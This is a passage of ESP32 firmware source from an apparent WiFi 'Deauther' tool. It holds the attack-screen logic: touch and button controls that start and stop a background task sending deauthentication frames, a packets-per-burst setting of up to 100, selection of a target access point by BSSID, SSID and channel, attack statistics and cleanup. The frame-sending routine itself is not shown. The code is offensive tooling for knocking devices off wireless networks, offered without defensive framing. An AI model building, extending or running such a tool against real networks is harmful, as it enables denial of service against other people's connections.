            else if (ty >= burstTouchY && ty <= burstTouchY + 20 && tx >= SCALE_X(150) && tx <= SCALE_X(180)) {
                if (packetsPerBurst < 100) {
                    packetsPerBurst += (packetsPerBurst >= 10) ? 5 : 1;
                    if (packetsPerBurst > 100) packetsPerBurst = 100;
                    drawAttackScreen();
                    delay(100);
                }
                consumeTouch();
            }
            // Bottom tab bar (bottom 30px)
            else if (ty >= (SCREEN_HEIGHT - 30) && ty <= SCREEN_HEIGHT) {
                const int tabY = SCREEN_HEIGHT - 16;
                const int tabBtnW = SCALE_W(57);
                // Start/Stop button: x=0-btnW
                if (tx >= 0 && tx <= tabBtnW) {
                    drawButton(0, tabY, tabBtnW, 16, attackRunning ? "Stop" : "Start", true, false);
                    if (!attackRunning) {
                        // Starting new attack — reset counters, launch Core 0 TX task
                        packetCount = 0;
                        successCount = 0;
                        consecutiveFailures = 0;
                        skullFrame = 0;
                        attackRunning = true;
                        startDeauthTask();
                    } else {
                        // Stopping attack — kill Core 0 TX task
                        stopDeauthTask();
                        attackRunning = false;
                    }
                    drawAttackScreen();
                    consumeTouch();
                    delay(50);
                }
                // Back button
                else if (tx >= SCALE_X(177) && tx <= SCALE_X(234)) {
                    drawButton(SCALE_X(177), tabY, tabBtnW, 16, "Back", true, false);
                    consumeTouch();
                    if (attackRunning) stopDeauthTask();  // Kill Core 0 task first
                    attackRunning = false;
                    selectedApIndex = -1;
                    exitAttackMode();  // Tear down raw ESP-IDF so Arduino scan works
                    scanNetworks();    // Rescan with Arduino WiFi
                    drawScanScreen();
                    delay(50);
                }
            }
        }

        // Hardware button handling
        if (buttonPressed(BTN_SELECT)) {
            if (!attackRunning) {
                packetCount = 0;
                successCount = 0;
                consecutiveFailures = 0;
                skullFrame = 0;
                attackRunning = true;
                startDeauthTask();
            } else {
                stopDeauthTask();
                attackRunning = false;
            }
            drawAttackScreen();
        }

        if (buttonPressed(BTN_LEFT)) {
            if (packetsPerBurst > 1) {
                packetsPerBurst -= (packetsPerBurst >= 10) ? 5 : 1;
                if (packetsPerBurst < 1) packetsPerBurst = 1;
                drawAttackScreen();
            }
        }

        if (buttonPressed(BTN_RIGHT)) {
            if (packetsPerBurst < 100) {
                packetsPerBurst += (packetsPerBurst >= 10) ? 5 : 1;
                if (packetsPerBurst > 100) packetsPerBurst = 100;
                drawAttackScreen();
            }
        }

        if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
            if (attackRunning) stopDeauthTask();  // Kill Core 0 task first
            attackRunning = false;
            selectedApIndex = -1;
            exitAttackMode();  // Tear down raw ESP-IDF so Arduino scan works
            scanNetworks();    // Rescan with Arduino WiFi
            drawScanScreen();
        }

        // ═══════════════════════════════════════════════════════════════════
        // ATTACK DISPLAY — Core 1 only (skulls + stats), Core 0 handles TX
        // No TX calls here — Core 0 task sends deauth frames at full speed
        // ═══════════════════════════════════════════════════════════════════
        if (attackRunning) {
            uint32_t now = millis();

            // Check if Core 0 flagged heap low — emergency stop
            if (dtHeapLow) {
                stopDeauthTask();
                attackRunning = false;
                drawAttackScreen();
                return;
            }

            // Skull spinner animation — 100ms throttle (smooth, independent of TX)
            static uint32_t lastSkullUpdate = 0;
            if (now - lastSkullUpdate >= 100) {
                drawSkullSpinner();
                drawSpinnerLabel();
                lastSkullUpdate = now;
            }

            // Stats display — 500ms throttle (reads volatile counters from Core 0)
            static uint32_t lastStatsUpdate = 0;
            if (now - lastStatsUpdate >= 500) {
                updateAttackStats();
                lastStatsUpdate = now;
            }
        }
    }
}

int getNetworkCount() { return networkCount; }
void selectTarget(int index) {
    if (index >= 0 && index < networkCount) {
        selectedApIndex = index;
        selectedAp = apList[index];
        selectedChannel = apList[index].primary;
    }
}
int getSelectedTarget() { return selectedApIndex; }
void startAttack() {
    if (!attackRunning) {
        packetCount = 0;
        successCount = 0;
        consecutiveFailures = 0;
        attackRunning = true;
        startDeauthTask();
    }
}
void stopAttack() {
    if (attackRunning) {
        stopDeauthTask();
        attackRunning = false;
    }
}
bool isAttackRunning() { return attackRunning; }
uint32_t getPacketCount() { return packetCount; }
uint32_t getSuccessCount() { return successCount; }
float getSuccessRate() { return (packetCount > 0) ? (float)successCount / packetCount * 100 : 0; }
void setPacketsPerBurst(int count) { packetsPerBurst = constrain(count, 1, 100); }
int getPacketsPerBurst() { return packetsPerBurst; }
bool isExitRequested() { return exitRequested; }

// Set target from WifiScan handoff - skips scan screen
void setTarget(const char* bssid, const char* ssid, int channel) {
    // Parse BSSID string "AA:BB:CC:DD:EE:FF" into bytes
    unsigned int b[6];
    if (sscanf(bssid, "%02X:%02X:%02X:%02X:%02X:%02X",
               &b[0], &b[1], &b[2], &b[3], &b[4], &b[5]) == 6) {
        for (int i = 0; i < 6; i++) {
            selectedAp.bssid[i] = (uint8_t)b[i];
        }
    }

    // Copy SSID
    strncpy((char*)selectedAp.ssid, ssid, 32);
    selectedAp.ssid[32] = '\0';

    // Set channel and auth (assume WPA2 for display)
    selectedAp.primary = channel;
    selectedAp.authmode = WIFI_AUTH_WPA2_PSK;

    // Mark as pre-set target
    selectedChannel = channel;
    selectedApIndex = 0;  // Valid index so attack screen shows
    targetPreset = true;

    #if CYD_DEBUG
    Serial.printf("[DEAUTH] Target preset: %s on ch%d\n", ssid, channel);
    #endif
}

void cleanup() {
    // Stop Core 0 TX task if running
    if (attackRunning || dtTxTaskRunning) {
        stopDeauthTask();
    }
    attackRunning = false;
    if (inAttackMode) {
        exitAttackMode();  // Tear down raw ESP-IDF first
    }
    if (apList) {
        free(apList);
        apList = nullptr;
    }
    networkCount = 0;
    selectedApIndex = -1;
    targetPreset = false;
    WiFi.mode(WIFI_OFF);  // Clean shutdown so next module starts fresh
    delay(50);
    initialized = false;
    exitRequested = false;

    #if CYD_DEBUG
    Serial.println("[DEAUTH] Cleanup complete — all Core 0 tasks terminated");
    #endif
}

}  // namespace Deauther
